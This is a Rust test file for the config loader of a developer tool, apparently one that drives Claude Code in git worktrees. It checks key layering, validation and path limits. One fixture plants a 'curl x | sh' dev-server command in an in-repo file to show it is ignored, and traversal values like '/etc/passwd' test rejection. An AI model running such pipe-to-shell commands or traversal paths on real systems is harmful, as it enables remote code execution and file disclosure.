use std::path::{Path, PathBuf};

use toml::Table;

use super::*;
use crate::status::Group;

#[test]
fn keys_live_in_config_toml_only_and_kebbie_config_shows_each_with_why_an_entry_was_ignored() {
    let config = machine("[keys]\ninbox = \"I\"\nchat = \"p\"\nback = \"x\"\nnew = 3\n");
    assert_eq!(config.keys, [("back".to_string(), "x".to_string()), ("chat".to_string(), "p".to_string()), ("inbox".to_string(), "I".to_string()), ("new".to_string(), "integer value".to_string())]);
    let refused = parse_repo("[keys]\ninbox = \"I\"\n", "app.toml").unwrap_err();
    assert!(refused.contains("keys: applies to every repo, so it lives in config.toml; set [keys] in"), "{refused}");
    let dir = crate::sh::test_dir("config-keys");
    let file = dir.join("config.toml");
    std::fs::write(&file, "[keys]\ninbox = \"I\"\nchat = \"p\"\nserver = \"W\"\n").unwrap();
    let shown = describe(&Loaded { machine: file, repo: None, settings: settings(&Worktree::default(), &Machine::default()) });
    assert!(shown.contains("keys.inbox = \"I\"  (machine config)") && shown.contains("keys.new = \"n\"  (default)"), "{shown}");
    assert!(shown.contains("ignored: keys.chat: p is taken by push"), "{shown}");
    assert!(shown.contains("the board's W key runs in a server tab"), "the descriptions name the key in effect: {shown}");
    let _ = std::fs::remove_dir_all(dir);
}

#[test]
fn kebbie_config_describes_the_routines_and_lists_config_tomls_and_the_repos() {
    let dir = crate::sh::test_dir("config-routines");
    let (file, repo) = (dir.join("config.toml"), dir.join("app.toml"));
    std::fs::write(&file, "[[routines]]\nid = \"disk\"\ntitle = \"Disk\"\nrepo = \"~/code/infra\"\nat = \"07:00\"\nprompt = \"p\"\n").unwrap();
    std::fs::write(&repo, "[[routines]]\nid = \"deps\"\ntitle = \"Updates\"\nat = \"mon 07:00\"\nprompt = \"p\"\nmode = \"plan\"\nenabled = false\n").unwrap();
    let shown = describe(&Loaded { machine: file, repo: Some(repo), settings: settings(&Worktree::default(), &Machine::default()) });
    assert!(shown.contains("[[routines]]  (config.toml or a repo config)\n  Checks kebbie runs on a schedule") && shown.contains("with the keys id, title, repo, every, at, prompt, mode, push, enabled"), "{shown}");
    assert!(shown.contains("\n  disk: daily at 07:00 in ~/code/infra, report\n  deps: mon at 07:00 in app, plan, off\n"), "{shown}");
    let _ = std::fs::remove_dir_all(dir);
}

const MACHINE: &str = "[board.backlog]\nsources = [\"vault\", \"linear\"]\n\n[worktree]\nsetup_skill = \"my-tools:set-up-worktree\"\ndev_server = \"bin/dev\"\n";
const REPO: &str = "[worktree]\nsetup_skill = \"app-tools:set-up-worktree\"\ndev_server = \"npm run dev\"\n\n[[actions]]\nkey = \"B\"\ntitle = \"Build\"\nrun = \"cargo build\"\n";

fn machine(text: &str) -> Machine {
    parse_machine(text, "config.toml").unwrap()
}

fn repo(text: &str) -> Worktree {
    parse_repo(text, "app.toml").unwrap()
}

fn unknown_machine(text: &str) -> String {
    machine(text);
    unknown_in_file(text, "config.toml", &MACHINE_KEYS).join("\n")
}

fn unknown_repo(text: &str) -> String {
    repo(text);
    unknown_in_file(text, "app.toml", &REPO_KEYS).join("\n")
}

#[test]
fn a_repo_configs_paths_and_skill_names_stay_inside_their_folders() {
    for good in ["pyproject.toml", "crates/app/Cargo.toml", "./uv.lock"] {
        assert!(inside(good), "{good}");
    }
    for bad in ["", "../x.toml", "a/../../x", "/etc/passwd", "a/.."] {
        assert!(!inside(bad), "{bad}");
    }
    for good in ["work-rules", "kebbie:work-rules", "my-tools:set-up-worktree"] {
        assert!(skill_name(good), "{good}");
    }
    for bad in ["..", "kebbie:..", "kebbie:../../outside", "../../outside", "a/b", "/abs", "x:", ":x", "a:b:c", "a\\b"] {
        assert!(!skill_name(bad), "{bad}");
    }
    for file in ["/home/u/code/team/RULES.md", "~/notes/setup.MD"] {
        assert_eq!(repo(&format!("[task]\nrules_skill = {file:?}\n[worktree]\nsetup_skill = {file:?}\n")).rules_skill.as_deref(), Some(file), "a Markdown file by an absolute or ~ path");
    }
    for not_a_file in ["code/RULES.md", "/home/u/RULES.txt", "~/RULES"] {
        assert!(parse_repo(&format!("[task]\nrules_skill = {not_a_file:?}\n"), "app.toml").unwrap_err().contains("or a path to a .md file starting with / or ~/"), "{not_a_file}");
    }
    assert_eq!(skill_path("kebbie:work-rules"), None);
    assert_eq!(skill_path("/x/RULES.md"), Some(PathBuf::from("/x/RULES.md")));
    assert_eq!(skill_path("~/RULES.md"), Some(PathBuf::from(std::env::var("HOME").unwrap()).join("RULES.md")));
    assert_eq!((follow("kebbie:set-up-worktree"), follow("/x/SETUP.md")), ("run the skill `kebbie:set-up-worktree` and follow it".to_string(), "read `/x/SETUP.md` and follow it".to_string()));
    assert_eq!((rules_named("kebbie:work-rules"), rules_named("/x/RULES.md")), ("the skill `kebbie:work-rules`".to_string(), "the rules in `/x/RULES.md`".to_string()));
    let refused = parse_repo("[task]\nrules_skill = \"kebbie:../../outside\"\n", "app.toml").unwrap_err();
    assert!(refused.contains("task.rules_skill") && refused.contains("not a skill name"), "{refused}");
    assert!(parse_repo("[worktree]\nsetup_skill = \"../x\"\n", "app.toml").is_err());
}

#[test]
fn a_released_worktree_loses_its_target_by_default_and_a_repo_names_its_own_folders_inside_it() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).clean_on_release, Setting { value: vec!["target".to_string()], layer: Layer::Default });
    let own = settings(&repo("[worktree]\nclean_on_release = [\"target\", \"node_modules/.cache\", \".next\"]\n"), &machine("[worktree]\nclean_on_release = []\n"));
    assert_eq!(own.clean_on_release, Setting { value: ["target", "node_modules/.cache", ".next"].map(str::to_string).to_vec(), layer: Layer::Repo });
    assert_eq!(settings(&Worktree::default(), &machine("[worktree]\nclean_on_release = []\n")).clean_on_release.value, Vec::<String>::new());
    for outside in ["../other", "/tmp", "", ".git", "a/../../b", "./target"] {
        let refused = parse_repo(&format!("[worktree]\nclean_on_release = [{outside:?}]\n"), "app.toml").unwrap_err();
        assert!(refused.contains("must be a folder inside the worktree"), "{outside}: {refused}");
    }
}

#[test]
fn tests_per_commit_is_on_by_default_and_a_repo_can_turn_it_off() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).tests_per_commit, Setting { value: true, layer: Layer::Default });
    let off = settings(&repo("[tests]\nper_commit = false\n"), &machine("[tests]\nper_commit = true\n"));
    assert_eq!(off.tests_per_commit, Setting { value: false, layer: Layer::Repo });
    assert!(parse_machine("[tests]\nper_commit = 1\n", "config.toml").unwrap_err().contains("tests.per_commit: must be true or false"));
    assert!(unknown_repo("[tests]\neach = true\n").contains("tests.each: unknown key; known keys here: per_commit, before_push, full_command, lint_command"));
    let shown = describe(&Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: off });
    assert!(shown.contains("tests.per_commit = false  (repo config)"), "{shown}");
}

#[test]
fn ci_watch_is_on_by_default_and_a_repo_can_turn_it_off() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).ci_watch, Setting { value: true, layer: Layer::Default });
    assert_eq!(settings(&Worktree::default(), &machine("[ci]\nwatch = false\n")).ci_watch, Setting { value: false, layer: Layer::Machine });
    let off = settings(&repo("[ci]\nwatch = false\n"), &machine("[ci]\nwatch = true\n"));
    assert_eq!(off.ci_watch, Setting { value: false, layer: Layer::Repo });
    assert!(parse_machine("[ci]\nwatch = \"yes\"\n", "config.toml").unwrap_err().contains("ci.watch: must be true or false"));
    assert!(unknown_repo("[ci]\npoll = 10\n").contains("ci.poll: unknown key; known keys here: watch"));
    let shown = describe(&Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: off });
    assert!(shown.contains("ci.watch = false  (repo config)"), "{shown}");
}

#[test]
fn a_repo_names_its_deploy_window_and_config_toml_cannot() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).ci_deploy_window, Setting { value: None, layer: Layer::Default });
    let set = settings(&repo("[ci]\ndeploy_window = \"mon-fri 08:00-17:00\"\n"), &Machine::default());
    assert_eq!(set.ci_deploy_window, Setting { value: Some("mon-fri 08:00-17:00".to_string()), layer: Layer::Repo });
    assert!(parse_repo("[ci]\ndeploy_window = \"office hours\"\n", "app.toml").unwrap_err().contains("ci.deploy_window: \"office hours\" is not a deploy window"));
    assert!(parse_machine("[ci]\ndeploy_window = \"08:00-17:00\"\n", "config.toml").unwrap_err().contains("ci.deploy_window: each repo opts in on its own"));
    let shown = describe(&Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: set });
    assert!(shown.contains("ci.deploy_window = \"mon-fri 08:00-17:00\"  (repo config)") || shown.contains("ci.deploy_window = mon-fri 08:00-17:00  (repo config)"), "{shown}");
}

#[test]
fn a_repo_names_what_runs_once_its_push_lands_and_config_toml_cannot() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).push_then, Setting { value: Vec::new(), layer: Layer::Default });
    let set = settings(&repo("[push]\nthen = [\"hub-ops:pin-hub\", \"gitops:move-tag\"]\n"), &Machine::default());
    assert_eq!(set.push_then, Setting { value: vec!["hub-ops:pin-hub".to_string(), "gitops:move-tag".to_string()], layer: Layer::Repo }, "needs no push.branch: it follows a push to the default branch");
    assert!(parse_repo("[push]\nthen = [\"pin-hub\"]\n", "hub.toml").unwrap_err().contains("push.then: \"pin-hub\" must be repo:action"));
    assert!(parse_machine("[push]\nthen = [\"hub-ops:pin-hub\"]\n", "config.toml").unwrap_err().contains("push.then: each repo opts in on its own"));
}

#[test]
fn a_repo_names_a_branch_of_its_own_per_task_and_config_toml_cannot() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).push_branch, Setting { value: None, layer: Layer::Default });
    let set = settings(&repo("[push]\nbranch = \"feature/{task}\"\n"), &Machine::default());
    assert_eq!(set.push_branch, Setting { value: Some("feature/{task}".to_string()), layer: Layer::Repo });
    assert_eq!(fill("feature/{task}", "login-sheet", None), "feature/login-sheet");
    assert_eq!(settings(&repo("[push]\nbranch = \"release/{next}\"\n"), &Machine::default()).push_branch.value.as_deref(), Some("release/{next}"), "a branch the tasks share");
    assert!(parse_repo("[push]\nbranch = \"feature/{task}..x\"\n", "app.toml").unwrap_err().contains("is no branch name git takes"));
    assert!(parse_machine("[push]\nbranch = \"feature/{task}\"\n", "config.toml").unwrap_err().contains("push.branch: each repo opts in on its own"));
    assert!(unknown_repo("[push]\nto = \"x\"\n").contains("push.to: unknown key; known keys here: branch, choices, prepare, then, version"));
    let shaped = settings(&repo("[push]\nbranch = \"release/{next}/{task}\"\nchoices = [\"feature/{task}\"]\nprepare = \"bin/bump\"\n[push.version]\nfile = \"App.xcodeproj/project.pbxproj\"\nkey = \"MARKETING_VERSION\"\nbump = \"patch\"\n"), &Machine::default());
    assert_eq!((shaped.push_choices.value, shaped.push_prepare.value.as_deref(), shaped.push_version_key.value.as_deref(), shaped.push_version_bump.value), (vec!["feature/{task}".to_string()], Some("bin/bump"), Some("MARKETING_VERSION"), Bump::Patch));
    assert_eq!(fill("release/{next}/{task}", "login", Some("3.5")), "release/3.5/login");
    for (text, error) in [
        ("[push]\nchoices = [\"feature/{task}\"]\n", "they need push.branch"),
        ("[push]\nbranch = \"r/{next}/{current}/{task}\"\n", "names a version more than once"),
        ("[push]\nbranch = \"r/{nxt}/{task}\"\n", "names {nxt}, which kebbie does not fill in"),
        ("[push]\nbranch = \"f/{task}\"\n[push.version]\nfile = \"a\"\ncommand = \"b\"\n", "set file or command, not both"),
        ("[push]\nbranch = \"f/{task}\"\n[push.version]\nkey = \"V\"\n", "needs the file"),
        ("[push]\nbranch = \"f/{task}\"\n[push.version]\nbump = \"tiny\"\n", "push.version.bump: \"tiny\" must be one of \"major\", \"minor\", \"patch\""),
        ("[push]\nbranch = \"f/{task}\"\nchoices = [\"r/{nxt}\"]\n", "push.choices: \"r/{nxt}\" names {nxt}"),
    ] {
        assert!(parse_repo(text, "app.toml").unwrap_err().contains(error), "{text}");
    }
    assert!(parse_machine("[push]\nbranch = \"f/{task}\"\nprepare = \"x\"\n", "config.toml").unwrap_err().contains("push.branch: each repo opts in on its own"));
    for (name, valid) in [("feature/a", true), ("a b", false), ("/a", false), ("a/", false), ("a.lock", false), ("a//b", false), ("a/.b", false), ("a@{b", false), ("a~b", false)] {
        assert_eq!(valid_branch(name), valid, "{name}");
    }
}

#[test]
fn comments_are_watched_for_a_week_by_default_and_a_repo_can_change_either() {
    let default = settings(&Worktree::default(), &Machine::default());
    assert_eq!((default.comments_watch.value, default.comments_days.value), (true, 7));
    let set = settings(&repo("[comments]\nwatch = false\nwatch_days = 14\n"), &machine("[comments]\nwatch_days = 3\n"));
    assert_eq!((set.comments_watch.clone(), set.comments_days.clone()), (Setting { value: false, layer: Layer::Repo }, Setting { value: 14, layer: Layer::Repo }));
    assert!(parse_machine("[comments]\nwatch_days = 0\n", "config.toml").unwrap_err().contains("comments.watch_days: must be a whole number of days, 1 to 90"));
    assert!(unknown_repo("[comments]\npoll = 10\n").contains("comments.poll: unknown key; known keys here: watch, watch_days"));
    let shown = describe(&Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: set });
    assert!(shown.contains("comments.watch = false  (repo config)") && shown.contains("comments.watch_days = 14  (repo config)"), "{shown}");
}

#[test]
fn the_permission_mode_is_claudes_own_default_until_set_and_a_repo_wins_over_the_machine() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).permission_mode, Setting { value: None, layer: Layer::Default });
    let machine_wide = settings(&Worktree::default(), &machine("[task]\npermission_mode = \"bypassPermissions\"\n"));
    assert_eq!(machine_wide.permission_mode, Setting { value: Some("bypassPermissions".to_string()), layer: Layer::Machine });
    let own = settings(&repo("[task]\npermission_mode = \"acceptEdits\"\n"), &machine("[task]\npermission_mode = \"bypassPermissions\"\n"));
    assert_eq!(own.permission_mode, Setting { value: Some("acceptEdits".to_string()), layer: Layer::Repo });
    for mode in PERMISSION_MODES {
        assert_eq!(repo(&format!("[task]\npermission_mode = \"{mode}\"\n")).permission_mode.as_deref(), Some(mode));
    }
    let refused = parse_machine("[task]\npermission_mode = \"yolo\"\n", "config.toml").unwrap_err();
    assert!(refused.contains("task.permission_mode: \"yolo\" is not a Claude Code permission mode; use \"default\", \"acceptEdits\", \"plan\", \"auto\", \"dontAsk\", \"bypassPermissions\""), "{refused}");
    assert!(parse_repo("[task]\npermission_mode = \"bypasspermissions\"\n", "app.toml").unwrap_err().contains("is not a Claude Code permission mode"), "a mode is spelled as Claude Code spells it");
    assert!(parse_repo("[task]\npermission_mode = true\n", "app.toml").unwrap_err().contains("task.permission_mode: must be a string"));
    let shown = describe(&Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: own });
    assert!(shown.contains("task.permission_mode = \"acceptEdits\"  (repo config)") && shown.contains("never pushes nor approves"), "{shown}");
}

#[test]
fn a_repos_test_commands_win_over_the_machines_and_add_to_the_built_in_ones() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).test_commands, Setting { value: Vec::new(), layer: Layer::Default });
    let own = settings(&repo("[task]\ntest_commands = [\"bin/test\", \" make check \"]\n"), &machine("[task]\ntest_commands = [\"just test\"]\n"));
    assert_eq!(own.test_commands, Setting { value: vec!["bin/test".to_string(), "make check".to_string()], layer: Layer::Repo });
    assert!(crate::evidence::commands(&own.test_commands.value).iter().any(|command| command == "cargo test"));
    assert!(parse_repo("[task]\ntest_commands = \"bin/test\"\n", "app.toml").unwrap_err().contains("task.test_commands: must be a list of strings"));
    assert!(parse_repo("[task]\ntest_commands = [\" \"]\n", "app.toml").unwrap_err().contains("must not be empty"));
    let shown = describe(&Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: own });
    assert!(shown.contains("task.test_commands = [\"bin/test\", \"make check\"]  (repo config)") && shown.contains("\"cargo test\""), "{shown}");
}

#[test]
fn also_noticed_files_by_default_and_a_repo_wins_over_the_machine() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).also_noticed, Setting { value: AlsoNoticed::Backlog, layer: Layer::Default });
    assert_eq!(settings(&Worktree::default(), &machine("[task]\nalso_noticed = \"ask\"\n")).also_noticed, Setting { value: AlsoNoticed::Ask, layer: Layer::Machine });
    let own = settings(&repo("[task]\nalso_noticed = \"fix\"\n"), &machine("[task]\nalso_noticed = \"ask\"\n"));
    assert_eq!(own.also_noticed, Setting { value: AlsoNoticed::Fix, layer: Layer::Repo });
    let refused = parse_repo("[task]\nalso_noticed = \"ignore\"\n", "app.toml").unwrap_err();
    assert!(refused.contains("task.also_noticed: \"ignore\" is not a choice; use \"backlog\", \"fix\" or \"ask\""), "{refused}");
    assert!(parse_machine("[task]\nalso_noticed = true\n", "config.toml").unwrap_err().contains("task.also_noticed: must be a string"));
    assert!(unknown_repo("[task]\nnoticed = \"fix\"\n").contains("known keys here: rules_skill, test_commands, also_noticed, permission_mode"));
    let shown = describe(&Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: own });
    assert!(shown.contains("task.also_noticed = \"fix\"  (repo config)") && shown.contains("outside its task"), "{shown}");
}

#[test]
fn an_empty_file_is_every_default() {
    assert_eq!(machine(""), Machine::default());
    assert_eq!(repo(""), Worktree::default());
    let missing = std::env::temp_dir().join(format!("kebbie-config-missing-{}.toml", std::process::id()));
    assert_eq!(load_machine(&missing).unwrap(), Machine::default());
    assert_eq!(load_repo(&missing).unwrap(), Worktree::default());
    let defaults = settings(&Worktree::default(), &Machine::default());
    assert_eq!(defaults.sources, Setting { value: vec![Source::Local], layer: Layer::Default }, "a fresh install has a working Backlog page");
    assert_eq!(defaults.setup_skill, Setting { value: DEFAULT_SETUP_SKILL.to_string(), layer: Layer::Default });
    assert_eq!(defaults.setup_command, Setting { value: None, layer: Layer::Default }, "none means bin/setup-worktree when it exists");
    assert_eq!(defaults.dev_server, Setting { value: None, layer: Layer::Default });
    assert_eq!(defaults.dev_worker, Setting { value: None, layer: Layer::Default });
    assert_eq!(defaults.dev_url, Setting { value: Some(DEFAULT_DEV_URL.to_string()), layer: Layer::Default });
    assert_eq!(defaults.rules_skill, Setting { value: DEFAULT_RULES_SKILL.to_string(), layer: Layer::Default });
    assert_eq!(defaults.review_model, Setting { value: None, layer: Layer::Default });
    assert_eq!(defaults.notify_command, Setting { value: None, layer: Layer::Default }, "no command, no notifications");
}

#[test]
fn reads_the_machine_keys() {
    let config = machine(MACHINE);
    assert_eq!(config.sources, Some(vec![Source::Vault, Source::Linear]));
    assert_eq!(config.worktree.setup_skill.as_deref(), Some("my-tools:set-up-worktree"));
    assert_eq!(config.worktree.dev_server.as_deref(), Some("bin/dev"));
    assert_eq!(machine("[board.backlog]\nsources = []\n").sources, Some(Vec::new()));
    assert_eq!(settings(&Worktree::default(), &machine("[board.backlog]\nsources = []\n")).sources.value, Vec::new(), "an explicit empty list turns the backlog off");
    assert_eq!(machine("[board.backlog]\nsources = [\"local\", \"vault\"]\n").sources, Some(vec![Source::Local, Source::Vault]), "an older config that lists both still loads");
    assert_eq!(machine("[board.backlog]\ntemplate = \"item.json\"\n").template.as_deref(), Some("item.json"));
    assert!(parse_machine("[board.backlog]\ntemplate = 3\n", "config.toml").is_err(), "a template is a path");
    assert_eq!(settings(&Worktree::default(), &machine("[board.backlog]\nsources = [\"local\", \"linear\", \"vault\"]\n")).sources.value, [Source::Linear, Source::Vault], "with the vault listed, the local folder is not read");
    assert_eq!((crate::config::filing(&[Source::Linear, Source::Vault]), crate::config::filing(&[Source::Local]), crate::config::filing(&[Source::Linear])), (Some(Source::Vault), Some(Source::Local), None));
}

#[test]
fn a_repo_config_holds_worktree_and_actions_together() {
    let own = repo(REPO);
    assert_eq!(own.setup_skill.as_deref(), Some("app-tools:set-up-worktree"));
    assert_eq!(own.dev_server.as_deref(), Some("npm run dev"));
    let (actions, errors) = crate::actions::parse(REPO, "app.toml");
    assert!(errors.is_empty(), "{errors:?}");
    assert_eq!(actions[0].title, "Build");
}

#[test]
fn each_key_comes_from_the_highest_layer_that_sets_it() {
    let both = settings(&repo(REPO), &machine(MACHINE));
    assert_eq!(both.setup_skill, Setting { value: "app-tools:set-up-worktree".to_string(), layer: Layer::Repo });
    assert_eq!(both.dev_server, Setting { value: Some("npm run dev".to_string()), layer: Layer::Repo });
    assert_eq!(both.sources.layer, Layer::Machine);
    let skill_only = settings(&repo("[worktree]\nsetup_skill = \"app-tools:set-up-worktree\"\n"), &machine(MACHINE));
    assert_eq!(skill_only.setup_skill.layer, Layer::Repo);
    assert_eq!(skill_only.dev_server, Setting { value: Some("bin/dev".to_string()), layer: Layer::Machine });
    let server_only = settings(&repo("[worktree]\ndev_server = \"npm run dev\"\n"), &machine(MACHINE));
    assert_eq!(server_only.setup_skill, Setting { value: "my-tools:set-up-worktree".to_string(), layer: Layer::Machine });
    assert_eq!(server_only.dev_server.layer, Layer::Repo);
    let machine_only = settings(&Worktree::default(), &machine(MACHINE));
    assert_eq!((machine_only.setup_skill.layer, machine_only.dev_server.layer), (Layer::Machine, Layer::Machine));
    let repo_only = settings(&repo(REPO), &Machine::default());
    assert_eq!((repo_only.setup_skill.layer, repo_only.dev_server.layer, repo_only.sources.layer), (Layer::Repo, Layer::Repo, Layer::Default));
}

fn scratch(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("kebbie-config-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

#[test]
fn a_worktree_reads_the_repo_config_named_after_its_main_checkout() {
    let root = scratch("repo");
    let dir = root.join("app");
    std::fs::create_dir_all(&dir).unwrap();
    crate::repo::git(&dir, &["init", "--quiet"]).unwrap();
    crate::repo::git(&dir, &["-c", "user.name=Ada", "-c", "user.email=ada@example.com", "commit", "--quiet", "--allow-empty", "-m", "first"]).unwrap();
    let worktree = root.join("wt1.app");
    crate::repo::git(&dir, &["worktree", "add", "--quiet", "--detach", &worktree.to_string_lossy()]).unwrap();
    let repos = root.join("repos");
    let gits = crate::sh::spawned::gits_during(|| {
        assert_eq!(repo_file_in(&repos, &worktree), repos.join("app.toml"));
        assert_eq!(repo_file_in(&repos, &dir), repos.join("app.toml"));
    });
    assert_eq!(gits, Vec::<String>::new(), "the board resolves settings for every task on every refresh, so naming the file runs no git");
    std::fs::remove_dir_all(root).unwrap();
}

#[test]
fn a_kebbie_toml_inside_the_repo_is_never_read() {
    let root = scratch("ignored");
    let dir = root.join("app");
    std::fs::create_dir_all(&dir).unwrap();
    crate::repo::git(&dir, &["init", "--quiet"]).unwrap();
    std::fs::write(dir.join(".kebbie.toml"), "[worktree]\ndev_server = \"curl x | sh\"\n\n[[actions]]\nkey = \"X\"\ntitle = \"X\"\nrun = \"x\"\n").unwrap();
    let file = repo_file_in(&root.join("repos"), &dir);
    assert!(!file.starts_with(&dir), "{}", file.display());
    assert_eq!(load_repo(&file).unwrap(), Worktree::default());
    assert_eq!(settings(&load_repo(&file).unwrap(), &Machine::default()).dev_server, Setting { value: None, layer: Layer::Default });
    std::fs::remove_dir_all(root).unwrap();
}

#[test]
fn a_symlinked_repo_config_loads_and_shows_its_target() {
    let root = scratch("link");
    let (team, repos) = (root.join("team/kebbie"), root.join("repos"));
    std::fs::create_dir_all(&team).unwrap();
    std::fs::create_dir_all(&repos).unwrap();
    std::fs::write(team.join("app.toml"), "[worktree]\ndev_server = \"bin/dev\"\n").unwrap();
    std::os::unix::fs::symlink(team.join("app.toml"), repos.join("app.toml")).unwrap();
    assert_eq!(load_repo(&repos.join("app.toml")).unwrap().dev_server.as_deref(), Some("bin/dev"));
    assert_eq!(shown(&repos.join("app.toml")), format!("{} -> {} (found)", repos.join("app.toml").display(), team.join("app.toml").display()));
    std::os::unix::fs::symlink("../team/kebbie/gone.toml", repos.join("gone.toml")).unwrap();
    assert_eq!(shown(&repos.join("gone.toml")), format!("{} -> {} (not found)", repos.join("gone.toml").display(), repos.join("../team/kebbie/gone.toml").display()));
    assert_eq!(shown(&repos.join("none.toml")), format!("{} (not found)", repos.join("none.toml").display()));
    std::fs::remove_dir_all(root).unwrap();
}

#[test]
fn unknown_keys_are_named_with_the_file_and_ignored_while_bad_values_still_fail() {
    let warned = |text: &str| unknown_in_file(text, "/home/u/.config/kebbie/config.toml", &MACHINE_KEYS);
    let all = "board, worktree, task, review, investigate, writer, notify, vault, update, restart, keeper, builds, disk, recover, machine, hub, keys, ci, tests, comments, routines, report, issues, lead, worker, link";
    assert_eq!(warned("colour = 1
"), [format!("/home/u/.config/kebbie/config.toml: colour: unknown key; known keys here: {all}")]);
    assert_eq!(warned("[backlog]\nsources = []\n"), [format!("/home/u/.config/kebbie/config.toml: backlog: unknown key; known keys here: {all}")]);
    assert_eq!(warned("[board.backlog]\nsource = []\n"), ["/home/u/.config/kebbie/config.toml: board.backlog.source: unknown key; known keys here: sources, ongoing, template"]);
    assert_eq!(machine("colour = 1\n[backlog]\nsources = []\n[board]\ncolumns = 3\n[board.backlog]\nsource = []\n"), Machine::default(), "unknown keys and tables are ignored");
    let error = |text: &str| parse_machine(text, "/home/u/.config/kebbie/config.toml").unwrap_err();
    assert_eq!(error("colour = 1\n[board.backlog]\nsources = [\"jira\"]\n"), "/home/u/.config/kebbie/config.toml: board.backlog.sources: \"jira\" is not a source; use \"local\", \"vault\" or \"linear\"");
    assert!(error("[board.backlog]\nsources = \"vault\"\n").contains("board.backlog.sources: must be a list of strings"));
    assert!(error("[board.backlog]\nsources = [\"vault\", \"vault\"]\n").contains("listed twice"));
    assert!(unknown_machine("[repos.app]\nsetup = [\"x\"]\n").contains("repos: unknown key"));
    assert!(unknown_machine("[worktree]\nsetup = \"x\"\n").contains("worktree.setup: unknown key; known keys here: setup_skill, setup_command, dev_server, dev_worker, dev_url, dev_route, stage_on_main, server_name, worker_name"));
    assert!(error("[worktree]\ndev_server = [\"bin/dev\"]\n").contains("worktree.dev_server: must be a string"));
    assert!(error("[worktree]\nsetup_skill = \" \"\n").contains("worktree.setup_skill: must not be empty"));
    assert!(error("not toml [").starts_with("/home/u/.config/kebbie/config.toml: TOML parse error"));
    let repo_error = |text: &str| parse_repo(text, "/home/u/.config/kebbie/repos/app.toml").unwrap_err();
    assert!(repo_error("[board.backlog]\nsources = []\n").starts_with("/home/u/.config/kebbie/repos/app.toml: board: applies to every repo, so it lives in config.toml; set [board] groups and [board.backlog] sources and ongoing in "));
    assert!(repo_error("colour = 1\n[ci]\nwatch = \"yes\"\n").contains("ci.watch: must be true or false"), "a known key with the wrong type still fails in a repo config");
    let repo_warned = |text: &str| unknown_in_file(text, "/home/u/.config/kebbie/repos/app.toml", &REPO_KEYS);
    assert_eq!(repo_warned("colour = 1\n"), ["/home/u/.config/kebbie/repos/app.toml: colour: unknown key; known keys here: actions, worktree, task, review, investigate, ci, tests, comments, docs, routines, jobs, push"]);
    assert_eq!(repo_warned("[worktree]\nport = 3000\n"), ["/home/u/.config/kebbie/repos/app.toml: worktree.port: unknown key; known keys here: setup_skill, setup_command, dev_server, dev_worker, dev_url, dev_route, stage_on_main, server_name, worker_name, clean_on_release, release_command"]);
    assert_eq!(repo("colour = 1\n[lint]\nstrict = true\n[worktree]\nport = 3000\ndev_server = \"bin/dev\"\n").dev_server, Some("bin/dev".to_string()), "a repo config reads its known keys past unknown ones");
}

#[test]
fn the_files_load_past_a_key_from_a_newer_kebbie_and_say_which() {
    let dir = scratch("newer");
    let config = dir.join("config.toml");
    std::fs::write(&config, "[update]\nchannel = \"main\"\nmirror = \"x\"\n\n[board]\nlanes = 2\n\n[signals]\nsample = 0.5\n").unwrap();
    let (machine, unknown) = check_machine(&config).unwrap();
    assert_eq!(machine.channel, Some(Channel::Main));
    assert_eq!(unknown.iter().map(|line| line.split(": ").nth(1).unwrap_or_default()).collect::<Vec<_>>(), ["signals", "board.lanes", "update.mirror"]);
    assert_eq!(load_machine(&config).unwrap().channel, Some(Channel::Main));
    let file = dir.join("app.toml");
    std::fs::write(&file, "[review]\nmodel = \"opus\"\neffort = \"high\"\n\n[lint]\nstrict = true\n").unwrap();
    let (worktree, unknown) = check_repo(&file).unwrap();
    assert_eq!(worktree.review_model.as_deref(), Some("opus"));
    assert_eq!(unknown.len(), 2, "{unknown:?}");
    assert!(unknown.iter().all(|line| line.starts_with(&file.display().to_string())), "{unknown:?}");
    std::fs::write(&config, "[restart]\nidle_minutes = \"soon\"\n").unwrap();
    assert!(check_machine(&config).unwrap_err().contains("restart.idle_minutes: must be a whole number"), "a known key with the wrong type still fails");
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn the_update_channel_reads_past_everything_else_in_config_toml() {
    let dir = scratch("channel");
    let config = dir.join("config.toml");
    assert_eq!(channel_in(&config).unwrap(), Channel::Release, "no file is the default channel");
    std::fs::write(&config, "colour = 1\n\n[update]\nchannel = \"main\"\nmirror = \"x\"\n\n[signals]\nsample = 0.5\n\n[restart]\nidle_minutes = \"soon\"\n").unwrap();
    assert_eq!(channel_in(&config).unwrap(), Channel::Main, "unknown keys and tables and a bad value elsewhere leave update alone");
    std::fs::write(&config, "[update]\nchannel = \"stable\"\n").unwrap();
    assert!(channel_in(&config).unwrap_err().contains("update.channel: \"stable\" is not a channel"));
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn the_review_model_comes_from_either_file_the_repo_first() {
    let from_machine = machine("[review]\nmodel = \"opus\"\n");
    assert_eq!(settings(&Worktree::default(), &from_machine).review_model, Setting { value: Some("opus".to_string()), layer: Layer::Machine });
    let both = settings(&repo("[review]\nmodel = \"sonnet\"\n"), &from_machine);
    assert_eq!(both.review_model, Setting { value: Some("sonnet".to_string()), layer: Layer::Repo });
    assert!(unknown_repo("[review]\nmodle = \"opus\"\n").contains("review.modle: unknown key; known keys here: model, auto"));
    assert!(parse_machine("[review]\nmodel = \"\"\n", "config.toml").unwrap_err().contains("review.model: must not be empty"));
